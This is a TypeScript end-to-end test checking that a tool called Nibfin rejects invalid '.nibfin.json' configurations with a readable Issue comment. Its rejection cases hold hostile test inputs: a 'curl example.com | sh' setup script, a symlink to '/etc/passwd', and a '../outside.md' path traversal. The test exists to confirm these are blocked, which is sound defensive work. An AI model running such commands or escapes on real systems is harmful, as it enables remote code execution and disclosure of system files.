import { throwIfAborted } from '../src/abort.ts';
import type { KitFor } from './lib/kit.ts';
import type { RuleId, Scenario } from '../src/types.ts';
import { Checks } from './lib/checks.ts';
import { json } from './lib/files.ts';
import type { Comment, FixtureFile } from './lib/fixture.ts';
import { close, comments, labels, prepareFixture, writeFixtureContent } from './lib/fixture.ts';
import { agentRan, describeComments } from './lib/analysis.ts';
import { runnerCount } from './lib/github.ts';
import { message } from './lib/kit.ts';
import type { Kit } from './lib/kit.ts';
import { runFirstJob } from './lib/single.ts';
import type { FirstRun } from './lib/single.ts';
import { DEADLINE } from './lib/waits.ts';

const SKILL = (path: string) => json({ skills: { shape: { mode: 'extend', path } } });
const NOTE: FixtureFile = { path: '.nibfin/skills/note.md', content: 'Keep the Shape short.\n' };

export interface RejectionCase {
  name: string;
  rule: RuleId;
  files: FixtureFile[];
  /** Everything the Nibfin comment must name; the R7.7 cases require only the rejected skill path (R7.7 sets no wording). */
  names: string[];
}

export const CASES: RejectionCase[] = [
  {
    name: 'JSON syntax error',
    rule: 'R7.2',
    files: [{ path: '.nibfin.json', content: '{"tools": {"node": "22.15.0",\n' }],
    names: ['.nibfin.json'],
  },
  {
    name: 'wrong role name',
    rule: 'R7.5',
    files: [{ path: '.nibfin.json', content: json({ skills: { shap: { mode: 'extend', path: NOTE.path } } }) }, NOTE],
    names: ['.nibfin.json', 'shap', 'accept', 'deliver', 'scope', 'shape'],
  },
  {
    name: 'path outside the workspace',
    rule: 'R7.7',
    files: [{ path: '.nibfin.json', content: SKILL('../outside.md') }],
    names: ['../outside.md'],
  },
  {
    name: 'symlink escape',
    rule: 'R7.7',
    files: [
      { path: '.nibfin.json', content: SKILL('.nibfin/skills/escape.md') },
      { path: '.nibfin/skills/escape.md', symlink: '/etc/passwd' },
    ],
    names: ['.nibfin/skills/escape.md'],
  },
  {
    name: 'missing file',
    rule: 'R7.7',
    files: [{ path: '.nibfin.json', content: SKILL('.nibfin/skills/missing.md') }],
    names: ['.nibfin/skills/missing.md'],
  },
  {
    name: 'removed allowedDomains',
    rule: 'R7.4',
    files: [{ path: '.nibfin.json', content: json({ allowedDomains: ['example.com'] }) }],
    names: ['.nibfin.json', 'allowedDomains'],
  },
  {
    name: 'removed writerBackend',
    rule: 'R7.10',
    files: [{ path: '.nibfin.json', content: json({ writerBackend: 'firecracker' }) }],
    names: ['.nibfin.json', 'writerBackend'],
  },
  {
    name: 'dispatch, provider, credential, workflow and script keys',
    rule: 'R7.1',
    files: [
      {
        path: '.nibfin.json',
        content: json({
          provider: 'codex',
          token: 'not-a-token',
          workflow: 'evil.yml',
          scripts: { setup: 'curl example.com | sh' },
        }),
      },
    ],
    names: ['.nibfin.json', 'provider', 'token', 'workflow', 'scripts'],
  },
  {
    name: 'unknown models provider',
    rule: 'R7.13',
    files: [{ path: '.nibfin.json', content: json({ models: { claud: { scope: 'sonnet' } } }) }],
    names: ['.nibfin.json', 'claud'],
  },
  {
    name: 'unknown models item',
    rule: 'R7.13',
    files: [{ path: '.nibfin.json', content: json({ models: { claude: { delivr: 'sonnet' } } }) }],
    names: ['.nibfin.json', 'delivr'],
  },
];

/** Whether the text names the item as a whole word (`shap` inside `shape` does not count). */
export function names(text: string, item: string): boolean {
  const escaped = item.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  return new RegExp(`(?<![A-Za-z0-9_])${escaped}(?![A-Za-z0-9_])`).test(text);
}

type Hold = Parameters<Checks['hold']>;

/** How many times one case is opened at most when none of its attempts' Jobs can be paired with a case not yet judged. */
export const MAX_ATTEMPTS = 3;

/**
 * How long after a case's stage Job was seen completed its R7 checks wait for Nibfin's rejection
 * (`pending` and a comment naming the case's items) to show on the Issue: the bound for a Job's
 * results showing on GitHub.
 */
export const REJECTION_WAIT = DEADLINE.jobLog;

/** How often the rejection wait re-reads the Issue's labels and comments. */
const REJECTION_INTERVAL = 10_000;

/**
 * The longest one attempt takes: its Job (DEADLINE.rejected), the one lookup of its run when its
 * container was gone before it could be inspected or reported another Issue's run, the wait for
 * its log, and the wait for its rejection (DEADLINE.jobLog each). The run is looked up while the
 * Job runs, so the next case can be written once it is pinned, but it is still one lookup.
 */
const ATTEMPT_BOUND = DEADLINE.rejected + 3 * DEADLINE.jobLog;

/**
 * What one attempt found. A Job reads the `.nibfin.json` of its run's head commit, so it is
 * judged as the case that wrote that commit (`caseIndex`), which need not be the case the
 * attempt was opened for:
 * - `judged`: `holds` are case `caseIndex`'s checks, read on the attempt's Issue (`at` names
 *   that Issue, the run and the head commit);
 * - `unattributed`: the Job cannot be paired with a case not yet judged (its run or head
 *   commit is unknown, the head commit pinned with its run differs from the one its stage Job
 *   names, no case wrote that commit, or that case already has a verdict or another attempt is
 *   judging it), so it says nothing about any case and the attempt may be repeated;
 * - `failed`: the attempt itself failed (a timeout, an abort, a failed read), with the reason;
 *   `caseIndex` and `at` are set when it failed while judging the case it had claimed.
 */
type Attempt =
  | { kind: 'judged'; caseIndex: number; holds: Hold[]; at: string }
  | { kind: 'unattributed'; detail: string }
  | { kind: 'failed'; error: string; caseIndex?: number; at?: string };

/**
 * Pairs a Job's head commit with the case to judge on it and claims that case at once, so no
 * other attempt judges it too: returns the case's index, or why no case can be judged on it.
 */
type Claim = (sha: string) => number | string;

/** An attempt's Issue, its run (and where that was found) and its head commit, as its reports name them. */
function where(repo: string, n: number, run: FirstRun | undefined, sha: string | undefined): string {
  const from = run?.from === 'container' ? 'its container' : "the Issue's runs";
  return `${repo}#${n} (run ${run ? `${run.id} from ${from}` : 'unknown'}, head commit ${sha ?? 'unknown'})`;
}

/**
 * Makes one attempt for case `k` on the commit already written for it (`commit`): opens its
 * fixture Issue, pins its first Job's run and that run's head commit from GitHub while the Job
 * runs, and judges the attempt on that pinned run only; when the stage Job's log names another
 * head commit, the Job is `unattributed`, naming both. The Job
 * read the `.nibfin.json` of that commit, so `claim` pairs it with the case that wrote it,
 * whichever case that is, and that case's checks are made on this attempt's Issue. Which commit
 * Nibfin's run uses is Nibfin's automatic workflow, which e2e does not judge, so a Job that
 * cannot be paired with a case not yet judged is returned as `unattributed`, never as a
 * failure. Once paired, the Issue's labels and comments are re-read until it shows `pending` and
 * a comment naming the case's items, or an agent is seen to have run, up to REJECTION_WAIT after
 * the stage Job was seen completed and never past `workEndsAt`; the checks are made on the last
 * read, and a failing one names that read and when it was made. It never rejects, and always
 * closes the Issue it opened. `onPinned` is called once, when the Job's run and its head commit
 * were read from GitHub or could not be found, so the caller may then write the next case: no
 * later write can change which run, or which head commit, this attempt is judged on.
 */
async function runAttempt(
  kit: Kit,
  repo: string,
  k: RejectionCase,
  commit: string,
  claim: Claim,
  onPinned: () => void,
  workEndsAt: number | undefined,
): Promise<Attempt> {
  let n: number | undefined;
  let owner: { caseIndex: number; at: string } | undefined;
  try {
    // After an abort no further Issue is opened, so no Nibfin Job is started for nothing.
    throwIfAborted(kit.signal);
    const job = await runFirstJob(kit, repo, {
      title: `e2e config rejection: ${k.name}`,
      file: 'config-rejections',
      deadlineMs: DEADLINE.rejected,
      stage: 'rejected',
      onOpen: (i) => (n = i),
      onRun: () => onPinned(),
    });
    // A Job with a log was read as completed: the rejection wait counts from here.
    const completedAt = kit.now();
    n = job.issue;
    // The head commit pinned with the run, read before the next case was written.
    const sha = job.run ? job.headSha : undefined;
    const logSha = job.log?.job.headSha || undefined;
    const at = where(repo, n, job.run, sha);
    if (!job.run) return { kind: 'unattributed', detail: `${at}: ${job.logError ?? 'its run is unknown'}` };
    if (!sha)
      return {
        kind: 'unattributed',
        detail: `${at}: its run's head commit could not be read (this case's commit is ${commit}): ${job.logError ?? 'its run names no head commit'}`,
      };
    if (logSha && logSha !== sha)
      return {
        kind: 'unattributed',
        detail: `${at}: its stage Job names head commit ${logSha}, not the head commit ${sha} read with its run (this case's commit is ${commit})`,
      };
    // Claimed before any await, so two attempts whose Jobs ran on one commit never both judge its case.
    const c = claim(sha);
    if (typeof c === 'string') return { kind: 'unattributed', detail: `${at}: ${c} (this case's commit is ${commit})` };
    owner = { caseIndex: c, at };
    const o = CASES[c] as RejectionCase;
    const read = await rejection(kit, repo, n, o, completedAt, workEndsAt);
    const { labels: l, comments: cs, missing } = read;
    const when = readTime(read, completedAt);
    const pending = l.includes('pending');
    const holds: Hold[] = [
      [
        o.rule,
        `${o.name}: the Issue gets pending`,
        pending,
        pending ? l.join(', ') : `labels: ${l.join(', ') || 'none'}; ${when}`,
      ],
    ];
    holds.push([
      o.rule,
      `${o.name}: the comment names ${o.names.join(', ')}`,
      missing.length === 0,
      missing.length ? `missing ${missing.join(', ')}; ${describeComments(cs)}; ${when}` : 'all named',
    ]);
    const ran = agentRan(l, cs);
    holds.push([o.rule, `${o.name}: no agent ran`, ran === undefined, ran ?? 'no shaped label, no Shape comment']);
    return { kind: 'judged', caseIndex: c, holds, at };
  } catch (error) {
    return { kind: 'failed', error: message(error), ...owner };
  } finally {
    if (n !== undefined) await close(kit, repo, n).catch(() => {});
  }
}

/** The last labels and comments the rejection wait read, when, and how its wait ended. */
interface RejectionRead {
  labels: string[];
  comments: Comment[];
  /** The case's items no comment names. */
  missing: string[];
  /** kit.now() of the read. */
  at: number;
  /** When the wait would have ended at the latest. */
  waitEnd: number;
  /** Whether the scenario's work limit, not REJECTION_WAIT, set waitEnd. */
  cutByWorkLimit: boolean;
  /** Whether the wait ended before waitEnd: the rejection showed, or an agent ran. */
  early: boolean;
}

/**
 * Re-reads case `o`'s Issue every REJECTION_INTERVAL until it shows `pending` and a comment naming
 * every one of `o.names`, or an agent is seen to have run (no rejection follows then), up to
 * REJECTION_WAIT after `completedAt` and never past `workEndsAt`; at that bound it returns the
 * last read instead of failing. It reads at least once. An abort or a failed read rejects.
 */
async function rejection(
  kit: Kit,
  repo: string,
  n: number,
  o: RejectionCase,
  completedAt: number,
  workEndsAt: number | undefined,
): Promise<RejectionRead> {
  const full = completedAt + REJECTION_WAIT;
  const cutByWorkLimit = workEndsAt !== undefined && workEndsAt < full;
  const waitEnd = cutByWorkLimit ? (workEndsAt as number) : full;
  for (;;) {
    throwIfAborted(kit.signal);
    const l = await labels(kit, repo, n);
    const cs = await comments(kit, repo, n);
    const at = kit.now();
    const text = cs.map((x) => x.body).join('\n');
    const missing = o.names.filter((s) => !names(text, s));
    const early = (l.includes('pending') && missing.length === 0) || agentRan(l, cs) !== undefined;
    if (early || at >= waitEnd) return { labels: l, comments: cs, missing, at, waitEnd, cutByWorkLimit, early };
    await kit.sleep(Math.min(REJECTION_INTERVAL, waitEnd - at));
  }
}

const seconds = (ms: number) => Math.max(0, Math.round(ms / 1000));

/** When a rejection read was made, relative to the stage Job's completion, and how long the wait could last. */
function readTime(r: RejectionRead, completedAt: number): string {
  const after = `read ${seconds(r.at - completedAt)} s after the stage Job was seen completed`;
  if (r.cutByWorkLimit && !r.early)
    return `${after} (wait cut at the scenario's work limit after ${seconds(r.waitEnd - completedAt)} s of ${seconds(REJECTION_WAIT)} s)`;
  return `${after} (waited up to ${seconds(REJECTION_WAIT)} s)`;
}

/**
 * Runs every case with at most `limit` attempts in flight. The sandbox is quiesced once; then,
 * from a queue that starts in CASES order, each attempt writes its case's files to main and
 * opens its Issue. The next attempt is written only after the previous attempt pinned its run
 * (the run's id and head commit, read from GitHub; its container's start alone does not fix
 * them) or after that attempt ended before pinning. So no write for a later case can change the
 * run, or the head commit, an earlier attempt is judged on. Between two writes there is then
 * that attempt's run lookup (at most DEADLINE.jobLog), not only its container start.
 *
 * Main's HEAD may not be what a run checks out, so a Job is attributed by the commit it
 * actually ran on: every written commit is recorded with its case, and a Job on the commit of
 * a case without a verdict judges that case, on that Job's Issue, whichever case's attempt it
 * was. A case gets one verdict; a case judged by another case's attempt leaves the queue, and
 * its own attempt's result is then discarded. An attempt that judged no case of its own puts
 * its case back in the queue, until it had MAX_ATTEMPTS attempts, another attempt
 * (ATTEMPT_BOUND) would pass `workEndsAt` (the scenario's work limit, in kit.now() time), or
 * `kit.signal` aborted. Such a case then fails with one `run state:` check listing every
 * attempt (its Issue, run, head commit and why it was not paired) and why no further one was
 * made, never with an R7 check. A retry prefers the case whose files main already holds, as it
 * then needs no new commit. Once `kit.signal` aborts, nothing more is written or opened and the
 * cases not yet attempted fail with the abort reason. Returns each case's holds, by case index.
 */
async function runCases(kit: Kit, repo: string, limit: number, workEndsAt?: number): Promise<Hold[][]> {
  const holds: Hold[][] = CASES.map(() => []);
  /** Each case's attempts that judged no case of its own, described. */
  const tries: string[][] = CASES.map(() => []);
  /** Cases with a verdict: judged, failed, or reported as run state. */
  const done = new Set<number>();
  /** Cases an attempt is judging right now; each gets its verdict from that attempt. */
  const claimed = new Set<number>();
  const failed = (i: number, error: unknown) => {
    if (done.has(i)) return;
    done.add(i);
    const k = CASES[i] as RejectionCase;
    holds[i]?.push([k.rule, `${k.name}: the case ran`, false, message(error)]);
  };
  const unjudged = (i: number, why: string) => {
    if (done.has(i)) return;
    done.add(i);
    const k = CASES[i] as RejectionCase;
    const list = (tries[i] ?? []).map((t, a) => `attempt ${a + 1}: ${t}`).join(', ');
    holds[i]?.push([
      k.rule,
      `${k.name}: the case ran`,
      false,
      `run state: no Job could be paired with a commit written for this case (${list}); no further attempt was made: ${why}`,
    ]);
  };
  let first: { commit: string } | undefined;
  try {
    first = await prepareFixture(kit, repo, { files: (CASES[0] as RejectionCase).files });
  } catch (error) {
    CASES.forEach((_, i) => failed(i, error));
    return holds;
  }
  /** Each commit an attempt wrote, with its case's index. */
  const written = new Map<string, number>();
  /** The case whose files main holds: the one written last. */
  let onMain: number | undefined;
  const claim: Claim = (sha) => {
    const j = written.get(sha);
    if (j === undefined) return 'no case wrote its head commit';
    const held = `its head commit holds the .nibfin.json of case '${(CASES[j] as RejectionCase).name}'`;
    if (done.has(j)) return `${held}, which was already judged`;
    if (claimed.has(j)) return `${held}, which another attempt is judging`;
    claimed.add(j);
    return j;
  };
  const queue = CASES.map((_, i) => i);
  /** Records an attempt of case `i` that judged no case of its own, and queues another unless a limit applies. */
  const retry = (i: number, detail: string) => {
    // A case judged, or being judged, by another case's attempt needs no further attempt.
    if (done.has(i) || claimed.has(i)) return;
    tries[i]?.push(detail);
    if ((tries[i]?.length ?? 0) >= MAX_ATTEMPTS) unjudged(i, `${MAX_ATTEMPTS} attempts were made`);
    else if (kit.signal.aborted) unjudged(i, message(kit.signal.reason));
    else if (workEndsAt !== undefined && kit.now() + ATTEMPT_BOUND > workEndsAt)
      unjudged(i, `another attempt could not end before the scenario's work limit (${new Date(workEndsAt).toISOString()})`);
    else queue.push(i);
  };
  const settle = (i: number, result: Attempt) => {
    if (result.kind === 'unattributed') return retry(i, result.detail);
    const j = result.caseIndex;
    if (j === undefined) {
      // A case another attempt is judging gets its verdict from that attempt.
      if (!claimed.has(i)) failed(i, result.kind === 'failed' ? result.error : '');
      return;
    }
    claimed.delete(j);
    const name = (CASES[j] as RejectionCase).name;
    if (result.kind === 'judged') {
      holds[j]?.push(...result.holds);
      done.add(j);
      if (j !== i) retry(i, `${result.at}: it ran on the commit of case '${name}' and was judged as that case`);
    } else {
      failed(j, result.error);
      if (j !== i) retry(i, `${result.at ?? 'its Job'}: it ran on the commit of case '${name}', whose judging failed: ${result.error}`);
    }
  };
  /** The next queued case to attempt: the one whose files main holds when it is queued, else the first. */
  const next = (): number | undefined => {
    for (let q = queue.length - 1; q >= 0; q--) if (done.has(queue[q] as number) || claimed.has(queue[q] as number)) queue.splice(q, 1);
    const tail = onMain === undefined ? -1 : queue.indexOf(onMain);
    return queue.splice(Math.max(tail, 0), 1)[0];
  };
  const inFlight = new Set<Promise<void>>();
  for (;;) {
    if (inFlight.size >= limit) {
      await Promise.race(inFlight);
      continue;
    }
    const i = next();
    if (i === undefined) {
      if (!inFlight.size) break;
      await Promise.race(inFlight);
      continue;
    }
    const k = CASES[i] as RejectionCase;
    let commit: string;
    try {
      // After an abort the remaining attempts fail with its reason and main is not written again.
      throwIfAborted(kit.signal);
      commit = first ? first.commit : (await writeFixtureContent(kit, repo, k.files)).commit;
      first = undefined;
    } catch (error) {
      if (tries[i]?.length) unjudged(i, message(error));
      else failed(i, error);
      continue;
    }
    written.set(commit, i);
    onMain = i;
    let pinned = () => {};
    const pin = new Promise<void>((resolve) => (pinned = resolve));
    const task: Promise<void> = runAttempt(kit, repo, k, commit, claim, () => pinned(), workEndsAt)
      .then((result) => settle(i, result))
      .finally(() => inFlight.delete(task));
    inFlight.add(task);
    await Promise.race([pin, task]);
  }
  return holds;
}

/**
 * Proposal R7.1, R7.2, R7.4, R7.5, R7.7, R7.10, R7.13: an invalid `.nibfin.json` rejects the Job
 * with a readable diagnostic. The cases' Jobs run together, never more than the Owner Runner count at
 * once; the next case is written only once the previous attempt pinned its run and head commit
 * from GitHub. Each case is judged on a Job whose run's head commit that case wrote, so on the
 * `.nibfin.json` that Job read, whichever case's Issue started it; a Job that cannot be paired
 * so is retried, then reported as run state, since which commit Nibfin's run uses is not what
 * these rules judge.
 */
export function configRejections(kitFor: KitFor): Scenario {
  return {
    id: 'config-rejections',
    rules: ['R7.1', 'R7.2', 'R7.4', 'R7.5', 'R7.7', 'R7.10', 'R7.13'],
    platforms: ['linux'],
    requires: ['nibfin'],
    async run(ctx) {
      const kit = kitFor(ctx);
      const repo = kit.sandbox.execution;
      const c = new Checks(kit.secrets());
      const limit = Math.max(1, runnerCount(kit.facts));
      // Replayed in CASES order, so the result lists the checks as a sequential run would.
      for (const caseHolds of await runCases(kit, repo, limit, ctx.workEndsAt)) for (const h of caseHolds) c.hold(...h);
      return c.outcome();
    },
  };
}
